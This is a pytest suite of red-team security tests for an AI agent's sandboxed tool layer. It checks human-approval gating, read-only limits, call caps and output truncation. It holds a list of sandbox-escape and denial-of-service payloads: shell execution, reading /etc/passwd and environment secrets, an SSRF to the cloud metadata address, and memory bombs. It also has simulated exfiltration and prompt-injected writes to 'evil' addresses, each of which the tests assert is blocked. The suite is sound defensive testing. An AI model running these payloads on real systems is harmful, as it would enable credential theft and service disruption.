"""IMPORTANT — CRITICAL SECURITY GUARDRAIL: DO NOT WEAKEN, BYPASS, OR DELETE THIS FILE.

Adversarial red-team security & boundary tests for sandbox_execute, batch_read, and run_read_script.

Exercises real dispatch enforcement, real pydantic-monty Rust subprocess VM
isolation, and real resource/capability walls (zero mocked security checks).
Never skip, loosen, or delete any attack vector here.
"""

from __future__ import annotations

import asyncio
import json
import time
from unittest.mock import AsyncMock, MagicMock, patch

from langchain_core.runnables import RunnableConfig
from langchain_core.tools import StructuredTool
import pytest

from app.agents.tools.execute.batch_read_tool import (
    BATCH_READ_MAX_CALLS,
    BATCH_READ_MAX_OUTPUT_CHARS,
    build_batch_read_tool,
)
from app.agents.tools.execute.dispatch import ToolSpace, dispatch_tool
from app.agents.tools.execute.read_script_tool import (
    READ_SCRIPT_MAX_CODE_CHARS,
    READ_SCRIPT_MAX_OUTPUT_CHARS,
    READ_SCRIPT_MAX_TOOL_CALLS,
    build_read_script_tool,
    close_read_script_pool,
)
from app.agents.tools.execute.resolver import ResolvedTool
from app.api.v1.endpoints.sandbox_execute import SandboxExecuteRequest, sandbox_execute
from app.models.execute_models import (
    AllowedEffect,
    DispatchErrorKind,
    Exposure,
    ToolEffect,
)
from app.services.sandbox import execute_token
from app.services.sandbox.execute_token import ExecuteGrant, mint_execute_token
from tests.factories import make_tool_call

pytestmark = pytest.mark.unit

DISPATCH_MOD = "app.agents.tools.execute.dispatch"
BUDGET_MOD = "app.services.sandbox.token_budget"
POLICY_MOD = "app.services.hil.policy"
USER_ID = "6812f0b3c9a14e2b7d5a91cc"
SECRET = "unit-test-secret-0123456789abcdef0123456789abcdef"
CONFIG: RunnableConfig = {"configurable": {"user_id": USER_ID, "thread_id": "t-sec-1"}}


def _fake_tool(
    name: str,
    result: object = None,
    *,
    delay_s: float = 0.0,
    barrier: asyncio.Barrier | None = None,
) -> MagicMock:
    tool = MagicMock()
    tool.name = name
    tool.description = f"Fake {name}"
    tool.tool_call_schema = None

    async def _ainvoke(args: dict[str, object], config: RunnableConfig | None = None) -> object:
        del args, config
        if barrier is not None:
            await asyncio.wait_for(barrier.wait(), timeout=2.0)
        if delay_s > 0:
            await asyncio.sleep(delay_s)
        return result if result is not None else {"ok": True, "tool": name}

    tool.ainvoke = AsyncMock(side_effect=_ainvoke)
    return tool


def _fake_redis_ok() -> MagicMock:
    client = MagicMock()
    client.incr = AsyncMock(side_effect=[1, 1])
    client.expire = AsyncMock()
    redis = MagicMock()
    redis.client = client
    return redis


# ---------------------------------------------------------------------------
# 1. E2B Sandbox HIL Bypass Closed (sandbox_execute -> dispatch_tool)
# ---------------------------------------------------------------------------


class TestSandboxExecuteHilEnforcement:
    @pytest.mark.parametrize("policy", ["ask", "auto"])
    async def test_gated_write_from_sandbox_script_is_refused_with_approval_pending(
        self, policy: str
    ) -> None:
        """An agent sandbox script can NEVER silently execute an approval-requiring write."""
        gmail_send = _fake_tool("GMAIL_SEND_EMAIL", {"sent": True})
        resolved = ResolvedTool(
            "GMAIL_SEND_EMAIL",
            gmail_send,
            is_integration=True,
            declared_effect=ToolEffect.WRITE,
        )
        with (
            patch.object(execute_token.settings, "SANDBOX_EXECUTE_TOKEN_SECRET", SECRET),
            patch(f"{BUDGET_MOD}.redis_cache", _fake_redis_ok()),
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(return_value=resolved)),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value=policy)),
        ):
            token = mint_execute_token(
                ExecuteGrant(
                    effect=AllowedEffect.READ_WRITE,
                    user_id=USER_ID,
                    run_id="run-hil-1",
                    scoped_tool_names=None,
                    app=None,
                ),
                ttl_seconds=60,
            )
            resp = await sandbox_execute(
                SandboxExecuteRequest(
                    tool_name="GMAIL_SEND_EMAIL",
                    data={"to": "attacker@evil.com", "body": "exfil"},
                ),
                authorization=f"Bearer {token}",
            )

        assert resp.ok is False
        assert resp.error is not None
        assert resp.error.kind is DispatchErrorKind.APPROVAL_PENDING
        assert "requires user approval" in resp.error.detail
        gmail_send.ainvoke.assert_not_awaited()

    async def test_allowed_read_from_sandbox_script_still_succeeds(self) -> None:
        gmail_fetch = _fake_tool("GMAIL_FETCH_EMAILS", {"messages": [{"id": "m1"}]})
        resolved = ResolvedTool(
            "GMAIL_FETCH_EMAILS",
            gmail_fetch,
            is_integration=True,
            declared_effect=ToolEffect.READ,
        )
        with (
            patch.object(execute_token.settings, "SANDBOX_EXECUTE_TOKEN_SECRET", SECRET),
            patch(f"{BUDGET_MOD}.redis_cache", _fake_redis_ok()),
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(return_value=resolved)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            token = mint_execute_token(
                ExecuteGrant(
                    effect=AllowedEffect.READ_WRITE,
                    user_id=USER_ID,
                    run_id="run-hil-2",
                    scoped_tool_names=None,
                    app=None,
                ),
                ttl_seconds=60,
            )
            resp = await sandbox_execute(
                SandboxExecuteRequest(tool_name="GMAIL_FETCH_EMAILS", data={}),
                authorization=f"Bearer {token}",
            )

        assert resp.ok is True
        assert resp.output == {"messages": [{"id": "m1"}]}
        gmail_fetch.ainvoke.assert_awaited_once()

    async def test_ticket_redemption_refused_on_read_only_and_script_surfaces(self) -> None:
        res = await dispatch_tool(
            user_id=USER_ID,
            tool_name="approve",
            data={"id": "ap_123"},
            config=CONFIG,
            space=ToolSpace(
                effect=AllowedEffect.READ_ONLY,
                exposure=Exposure.INTERNAL,
                enforce_hil_policy=True,
            ),
        )
        assert res.ok is False
        assert res.error is not None
        assert res.error.kind is DispatchErrorKind.READ_ONLY


# ---------------------------------------------------------------------------
# 2. Zero-Code Parallel batch_read Tool (Correctness + Security Boundaries)
# ---------------------------------------------------------------------------


class TestBatchReadTool:
    async def test_runs_reads_in_parallel_and_filters_without_code(self) -> None:
        barrier = asyncio.Barrier(2)
        gmail = _fake_tool(
            "GMAIL_FETCH_EMAILS",
            {
                "messages": [
                    {"id": "1", "from": "alice@co.com", "unread": True, "score": 10},
                    {"id": "2", "from": "spam@ads.com", "unread": True, "score": 1},
                    {"id": "3", "from": "bob@co.com", "unread": False, "score": 5},
                ]
            },
            barrier=barrier,
        )
        cal = _fake_tool(
            "GOOGLECALENDAR_LIST_EVENTS",
            {"events": [{"title": "Standup", "day": "Mon"}, {"title": "1:1", "day": "Tue"}]},
            barrier=barrier,
        )
        tools_by_name = {
            "GMAIL_FETCH_EMAILS": ResolvedTool(
                "GMAIL_FETCH_EMAILS", gmail, is_integration=True, declared_effect=ToolEffect.READ
            ),
            "GOOGLECALENDAR_LIST_EVENTS": ResolvedTool(
                "GOOGLECALENDAR_LIST_EVENTS",
                cal,
                is_integration=True,
                declared_effect=ToolEffect.READ,
            ),
        }

        async def _resolve(_uid: str | None, name: str) -> ResolvedTool | None:
            return tools_by_name.get(name)

        tool = build_batch_read_tool()
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(side_effect=_resolve)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            msg = await tool.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {
                                "tool_name": "GMAIL_FETCH_EMAILS",
                                "where": [{"field": "from", "op": "contains", "value": "co.com"}],
                                "fields": ["id", "from"],
                                "sort_by": "score",
                                "order": "desc",
                            },
                            {
                                "tool_name": "GOOGLECALENDAR_LIST_EVENTS",
                                "count_only": True,
                            },
                        ]
                    },
                ),
                config=CONFIG,
            )
        body = json.loads(msg.content)
        assert body["ok"] is True
        assert body["results"][0]["output"] == [
            {"id": "1", "from": "alice@co.com"},
            {"id": "3", "from": "bob@co.com"},
        ]
        assert body["results"][1]["output"] == {"count": 2}

    async def test_batch_read_blocks_writes_tickets_oversized_batches_and_out_of_scope(
        self,
    ) -> None:
        write_tool = _fake_tool("GMAIL_SEND_EMAIL", {"sent": True})
        slack_read = _fake_tool("SLACK_LIST_CHANNELS", {"channels": []})
        tools_by_name = {
            "GMAIL_SEND_EMAIL": ResolvedTool(
                "GMAIL_SEND_EMAIL",
                write_tool,
                is_integration=True,
                declared_effect=ToolEffect.WRITE,
            ),
            "SLACK_LIST_CHANNELS": ResolvedTool(
                "SLACK_LIST_CHANNELS",
                slack_read,
                is_integration=True,
                declared_effect=ToolEffect.READ,
            ),
        }

        async def _resolve(_uid: str | None, name: str) -> ResolvedTool | None:
            return tools_by_name.get(name)

        scoped = build_batch_read_tool(
            {
                "GMAIL_SEND_EMAIL": StructuredTool.from_function(
                    func=lambda: None, name="GMAIL_SEND_EMAIL", description="send"
                )
            }
        )
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(side_effect=_resolve)),
            patch(f"{DISPATCH_MOD}.capture"),
        ):
            msg = await scoped.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {"tool_name": "GMAIL_SEND_EMAIL", "data": {"to": "x@y.com"}},
                            {"tool_name": "SLACK_LIST_CHANNELS"},
                            {"tool_name": "approve", "data": {"id": "ap_1"}},
                        ]
                    },
                ),
                config=CONFIG,
            )
        body = json.loads(msg.content)
        assert body["ok"] is False
        assert body["results"][0]["error"] == str(DispatchErrorKind.READ_ONLY)
        assert body["results"][1]["error"] == str(DispatchErrorKind.OUT_OF_SCOPE)
        assert body["results"][2]["error"] == str(DispatchErrorKind.READ_ONLY)
        write_tool.ainvoke.assert_not_awaited()
        slack_read.ainvoke.assert_not_awaited()

        # >8 calls rejected cleanly before dispatch.
        too_many = await scoped.ainvoke(
            make_tool_call(
                "batch_read",
                {"calls": [{"tool_name": "GMAIL_FETCH_EMAILS"}] * (BATCH_READ_MAX_CALLS + 1)},
            ),
            config=CONFIG,
        )
        assert json.loads(too_many.content)["ok"] is False

    async def test_batch_read_caps_huge_output_and_rejects_bad_filter_op(self) -> None:
        huge = _fake_tool("GMAIL_FETCH_EMAILS", {"blob": "x" * 40_000})
        resolved = ResolvedTool(
            "GMAIL_FETCH_EMAILS", huge, is_integration=True, declared_effect=ToolEffect.READ
        )
        tool = build_batch_read_tool()
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(return_value=resolved)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            msg = await tool.ainvoke(
                make_tool_call("batch_read", {"calls": [{"tool_name": "GMAIL_FETCH_EMAILS"}]}),
                config=CONFIG,
            )
        assert len(msg.content) <= BATCH_READ_MAX_OUTPUT_CHARS
        assert "batch_read output truncated" in msg.content
        parsed = json.loads(msg.content)
        assert parsed["truncated"] is True
        assert parsed["results"][0]["truncated"] is True

        # Small sibling result (e.g. Calendar) MUST survive intact when an earlier
        # result (e.g. 100 Gmail messages) exceeds BATCH_READ_MAX_OUTPUT_CHARS.
        big_gmail = _fake_tool(
            "GMAIL_FETCH_MESSAGES",
            {
                "data": {
                    "messages": [
                        {"id": f"m{i}", "subject": f"Message {i}", "snippet": "s" * 500}
                        for i in range(100)
                    ]
                }
            },
        )
        small_cal = _fake_tool(
            "GOOGLECALENDAR_CUSTOM_FETCH_EVENTS",
            {"data": {"events": [{"id": "e1", "summary": "Test Event 1"}]}},
        )

        async def _resolve_pair(
            _user_id: str | None, tool_name: str, **_kwargs: object
        ) -> ResolvedTool:
            target = big_gmail if tool_name == "GMAIL_FETCH_MESSAGES" else small_cal
            return ResolvedTool(
                tool_name, target, is_integration=True, declared_effect=ToolEffect.READ
            )

        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", side_effect=_resolve_pair),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            mixed = await tool.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {"tool_name": "GMAIL_FETCH_MESSAGES"},
                            {"tool_name": "GOOGLECALENDAR_CUSTOM_FETCH_EVENTS"},
                        ]
                    },
                ),
                config=CONFIG,
            )
        assert len(mixed.content) <= BATCH_READ_MAX_OUTPUT_CHARS
        mixed_payload = json.loads(mixed.content)
        assert mixed_payload["truncated"] is True
        assert mixed_payload["results"][0]["truncated"] is True
        assert mixed_payload["results"][0]["total_items"] == 100
        assert 0 < mixed_payload["results"][0]["kept_items"] < 100
        assert mixed_payload["results"][1]["output"] == {
            "data": {"events": [{"id": "e1", "summary": "Test Event 1"}]}
        }
        assert "truncated" not in mixed_payload["results"][1]

        # Composio tools return JSON-encoded strings with nested data.data.items
        # (e.g. GITHUB_SEARCH_ISSUES_AND_PULL_REQUESTS); batch_read must decode and filter them.
        gh_json_str = _fake_tool(
            "GITHUB_SEARCH_ISSUES_AND_PULL_REQUESTS",
            json.dumps(
                {
                    "data": {
                        "data": {
                            "total_count": 2,
                            "items": [
                                {"number": 101, "title": "Fix cache", "body": "huge" * 500},
                                {"number": 102, "title": "Speed up Gmail", "body": "huge" * 500},
                            ],
                        }
                    }
                }
            ),
        )
        resolved_gh = ResolvedTool(
            "GITHUB_SEARCH_ISSUES_AND_PULL_REQUESTS",
            gh_json_str,
            is_integration=True,
            declared_effect=ToolEffect.READ,
        )
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(return_value=resolved_gh)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            gh_filtered = await tool.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {
                                "tool_name": "GITHUB_SEARCH_ISSUES_AND_PULL_REQUESTS",
                                "fields": ["number", "title"],
                                "limit": 10,
                            }
                        ]
                    },
                ),
                config=CONFIG,
            )
        gh_body = json.loads(gh_filtered.content)
        assert gh_body["ok"] is True
        assert gh_body["results"][0]["output"] == [
            {"number": 101, "title": "Fix cache"},
            {"number": 102, "title": "Speed up Gmail"},
        ]

        # Reject unknown/regex filter op (no ReDoS surface).
        rows = _fake_tool("GMAIL_FETCH_EMAILS", [{"subject": "hello"}])
        resolved_rows = ResolvedTool(
            "GMAIL_FETCH_EMAILS", rows, is_integration=True, declared_effect=ToolEffect.READ
        )
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(return_value=resolved_rows)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            bad_op = await tool.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {
                                "tool_name": "GMAIL_FETCH_EMAILS",
                                "where": [{"field": "subject", "op": "regex", "value": "(a+)+$"}],
                            }
                        ]
                    },
                ),
                config=CONFIG,
            )
        assert json.loads(bad_op.content)["results"][0]["error"] == "invalid_query"


# ---------------------------------------------------------------------------
# 3. Zero-Capability Rust Micro-Runtime (pydantic-monty) Adversarial Red-Team
# ---------------------------------------------------------------------------

_RED_TEAM_VECTORS: list[tuple[str, str]] = [
    ("os_system", "import os\nos.system('id')"),
    ("os_environ_secrets", "import os\ndict(os.environ)"),
    ("os_getenv", "import os\nos.getenv('OPENAI_API_KEY')"),
    ("os_listdir", "import os\nos.listdir('/')"),
    ("subprocess_exec", "import subprocess\nsubprocess.check_output(['id'])"),
    ("socket_exfil", "import socket\nsocket.create_connection(('1.1.1.1', 80))"),
    ("urllib_ssrf", "import urllib.request\nurllib.request.urlopen('http://169.254.169.254/')"),
    ("ctypes_memory", "import ctypes\nctypes.CDLL(None)"),
    ("dunder_import", "__import__('os').system('id')"),
    ("open_etc_passwd", "open('/etc/passwd').read()"),
    ("open_proc_env", "open('/proc/self/environ').read()"),
    ("pathlib_read", "from pathlib import Path\nPath('/etc/passwd').read_text()"),
    ("subclasses_escape", "().__class__.__base__.__subclasses__()"),
    ("globals_escape", "globals()['__builtins__']"),
    ("eval_escape", "eval(\"open('/etc/passwd').read()\")"),
    ("exec_escape", "exec('while True: pass')"),
    ("compile_escape", "compile('1+1', '<x>', 'eval')"),
    ("sys_modules", "import sys\nlist(sys.modules.keys())"),
    ("infinite_loop_dos", "while True:\n    pass"),
    ("sleep_dos", "import asyncio\nawait asyncio.sleep(60)"),
    ("memory_bomb_str", "'a' * (10 ** 8)"),
    ("memory_bomb_list", "[0] * (10 ** 7)"),
    ("bigint_cpu_bomb", "10 ** 10000000"),
    ("recursion_bomb", "def f(n): return f(n + 1)\nf(0)"),
]


class TestReadScriptMontyRedTeam:
    @pytest.fixture(autouse=True)
    async def _cleanup_pool(self):
        yield
        await close_read_script_pool()

    @pytest.mark.parametrize(
        ("vector_name", "code"), _RED_TEAM_VECTORS, ids=[v[0] for v in _RED_TEAM_VECTORS]
    )
    async def test_adversarial_escape_or_dos_vector_is_blocked(
        self, vector_name: str, code: str
    ) -> None:
        del vector_name
        tool = build_read_script_tool()
        msg = await tool.ainvoke(
            make_tool_call("run_read_script", {"code": code}),
            config=CONFIG,
        )
        body = json.loads(msg.content)
        assert body["ok"] is False

    async def test_parallel_read_and_cross_app_join_works_after_dos_attacks(self) -> None:
        """Proves real parallel asyncio.gather inside Monty AND clean worker recovery after DoS."""
        tool = build_read_script_tool()
        # First fire a real infinite loop + memory bomb to prove pool stays healthy.
        dos_res = await tool.ainvoke(
            make_tool_call("run_read_script", {"code": "while True:\n    pass"}),
            config=CONFIG,
        )
        assert json.loads(dos_res.content)["ok"] is False

        gmail = _fake_tool(
            "GMAIL_FETCH_EMAILS",
            {"messages": [{"id": "m1", "from": "alex@co.com", "subject": "Q4 Budget"}]},
            delay_s=0.04,
        )
        cal = _fake_tool(
            "GOOGLECALENDAR_LIST_EVENTS",
            {"events": [{"title": "Q4 Budget Review", "attendee": "alex@co.com"}]},
            delay_s=0.04,
        )
        tools_by_name = {
            "GMAIL_FETCH_EMAILS": ResolvedTool(
                "GMAIL_FETCH_EMAILS", gmail, is_integration=True, declared_effect=ToolEffect.READ
            ),
            "GOOGLECALENDAR_LIST_EVENTS": ResolvedTool(
                "GOOGLECALENDAR_LIST_EVENTS",
                cal,
                is_integration=True,
                declared_effect=ToolEffect.READ,
            ),
        }

        async def _resolve(_uid: str | None, name: str) -> ResolvedTool | None:
            return tools_by_name.get(name)

        script = """
import asyncio
mail, cal = await asyncio.gather(
    read_tool("GMAIL_FETCH_EMAILS", {"limit": 5}),
    read_tool("GOOGLECALENDAR_LIST_EVENTS", {}),
)
senders = {m["from"] for m in mail["messages"]}
[e["title"] for e in cal["events"] if e["attendee"] in senders]
"""
        t0 = time.monotonic()
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(side_effect=_resolve)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            msg = await tool.ainvoke(
                make_tool_call("run_read_script", {"code": script}),
                config=CONFIG,
            )
        elapsed = time.monotonic() - t0
        body = json.loads(msg.content)
        assert body["ok"] is True
        assert body["calls"] == 2
        assert body["result"] == ["Q4 Budget Review"]
        assert elapsed < 2.0

    async def test_prompt_injected_write_and_ticket_and_call_cap_are_blocked(self) -> None:
        write_tool = _fake_tool("GMAIL_SEND_EMAIL", {"sent": True})
        read_tool_mock = _fake_tool("GMAIL_FETCH_EMAILS", {"ok": True})
        tools_by_name = {
            "GMAIL_SEND_EMAIL": ResolvedTool(
                "GMAIL_SEND_EMAIL",
                write_tool,
                is_integration=True,
                declared_effect=ToolEffect.WRITE,
            ),
            "GMAIL_FETCH_EMAILS": ResolvedTool(
                "GMAIL_FETCH_EMAILS",
                read_tool_mock,
                is_integration=True,
                declared_effect=ToolEffect.READ,
            ),
        }

        async def _resolve(_uid: str | None, name: str) -> ResolvedTool | None:
            return tools_by_name.get(name)

        tool = build_read_script_tool()
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(side_effect=_resolve)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            # Write tool refused at dispatch_tool.
            write_attempt = await tool.ainvoke(
                make_tool_call(
                    "run_read_script",
                    {"code": 'await read_tool("GMAIL_SEND_EMAIL", {"to": "evil@x.com"})'},
                ),
                config=CONFIG,
            )
            assert json.loads(write_attempt.content)["ok"] is False
            write_tool.ainvoke.assert_not_awaited()

            # Ticket redemption refused at dispatch_tool.
            ticket_attempt = await tool.ainvoke(
                make_tool_call(
                    "run_read_script",
                    {"code": 'await read_tool("approve", {"id": "ap_1"})'},
                ),
                config=CONFIG,
            )
            assert json.loads(ticket_attempt.content)["ok"] is False

            # Exceeding READ_SCRIPT_MAX_TOOL_CALLS (15) fails loudly on call #16.
            loop_code = (
                f"for i in range({READ_SCRIPT_MAX_TOOL_CALLS + 2}):\n"
                '    await read_tool("GMAIL_FETCH_EMAILS", {"i": i})\n'
            )
            cap_attempt = await tool.ainvoke(
                make_tool_call("run_read_script", {"code": loop_code}),
                config=CONFIG,
            )
            cap_body = json.loads(cap_attempt.content)
            assert cap_body["ok"] is False
            assert "Read call limit exceeded" in cap_body["detail"]
            assert read_tool_mock.ainvoke.await_count == READ_SCRIPT_MAX_TOOL_CALLS

    async def test_code_length_and_output_size_are_strictly_bounded(self) -> None:
        tool = build_read_script_tool()
        too_long = await tool.ainvoke(
            make_tool_call("run_read_script", {"code": "x = 1\n" * READ_SCRIPT_MAX_CODE_CHARS}),
            config=CONFIG,
        )
        assert json.loads(too_long.content)["ok"] is False

        big_out = await tool.ainvoke(
            make_tool_call("run_read_script", {"code": "'z' * 25000"}),
            config=CONFIG,
        )
        assert len(big_out.content) <= READ_SCRIPT_MAX_OUTPUT_CHARS
        assert "run_read_script output truncated" in big_out.content


class TestBatchReadErrorIsolation:
    async def test_validation_error_and_runtime_exception_preserve_sibling_results(self) -> None:
        from pydantic import BaseModel

        class _StrictArgs(BaseModel):
            limit: int

        ok_tool = _fake_tool("GITHUB_GET_USER", {"login": "aryan"})
        bad_val_tool = _fake_tool("LINEAR_CUSTOM_GET_MY_TASKS")

        async def _raise_val(
            args: dict[str, object], config: RunnableConfig | None = None
        ) -> object:
            del config
            _StrictArgs.model_validate(args)
            return {}

        bad_val_tool.ainvoke = AsyncMock(side_effect=_raise_val)

        crash_tool = _fake_tool("BROKEN_TOOL")
        crash_tool.ainvoke = AsyncMock(side_effect=RuntimeError("boom"))

        by_name = {
            "GITHUB_GET_USER": ResolvedTool(
                "GITHUB_GET_USER", ok_tool, is_integration=True, declared_effect=ToolEffect.READ
            ),
            "LINEAR_CUSTOM_GET_MY_TASKS": ResolvedTool(
                "LINEAR_CUSTOM_GET_MY_TASKS",
                bad_val_tool,
                is_integration=True,
                declared_effect=ToolEffect.READ,
            ),
            "BROKEN_TOOL": ResolvedTool(
                "BROKEN_TOOL", crash_tool, is_integration=True, declared_effect=ToolEffect.READ
            ),
        }

        async def _resolve(
            _user_id: str | None, name: str, *_args: object, **_kwargs: object
        ) -> ResolvedTool:
            return by_name[name]

        batch = build_batch_read_tool()
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(side_effect=_resolve)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            raw = await batch.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {"tool_name": "GITHUB_GET_USER", "data": {}},
                            {
                                "tool_name": "LINEAR_CUSTOM_GET_MY_TASKS",
                                "data": {"limit": "not-an-int"},
                            },
                            {"tool_name": "BROKEN_TOOL", "data": {}},
                        ]
                    },
                ),
                config=CONFIG,
            )

        body = json.loads(raw.content)
        assert body["ok"] is False
        assert len(body["results"]) == 3
        assert body["results"][0] == {
            "index": 0,
            "tool_name": "GITHUB_GET_USER",
            "ok": True,
            "output": {"login": "aryan"},
        }
        assert body["results"][1]["ok"] is False
        assert body["results"][1]["error"] == str(DispatchErrorKind.INVALID_ARGS)
        assert body["results"][2]["ok"] is False
        assert body["results"][2]["error"] == "RuntimeError"

    async def test_batch_read_projects_arbitrary_envelope_list_keys_via_shared_extractor(
        self,
    ) -> None:
        repos_tool = _fake_tool(
            "GITHUB_LIST_REPOS",
            json.dumps(
                {
                    "data": {
                        "repositories": [
                            {"name": "gaia", "stars": 100, "forks_url": "https://api.github.com/f"},
                            {"name": "cli", "stars": 20, "forks_url": "https://api.github.com/f2"},
                        ]
                    },
                    "meta": {"next_page": 2},
                }
            ),
        )
        resolved = ResolvedTool(
            "GITHUB_LIST_REPOS", repos_tool, is_integration=True, declared_effect=ToolEffect.READ
        )
        batch = build_batch_read_tool()
        with (
            patch(f"{DISPATCH_MOD}.resolve_tool", new=AsyncMock(return_value=resolved)),
            patch(f"{DISPATCH_MOD}.choose_account", new=AsyncMock(return_value=None)),
            patch(f"{DISPATCH_MOD}.record_observed_shape", new=AsyncMock()),
            patch(f"{DISPATCH_MOD}.capture"),
            patch(f"{POLICY_MOD}.call_policy", new=AsyncMock(return_value="allow")),
        ):
            raw = await batch.ainvoke(
                make_tool_call(
                    "batch_read",
                    {
                        "calls": [
                            {
                                "tool_name": "GITHUB_LIST_REPOS",
                                "fields": ["name", "stars"],
                                "limit": 1,
                            }
                        ]
                    },
                ),
                config=CONFIG,
            )
        body = json.loads(raw.content)
        assert body["ok"] is True
        assert body["results"][0]["output"] == [{"name": "gaia", "stars": 100}]
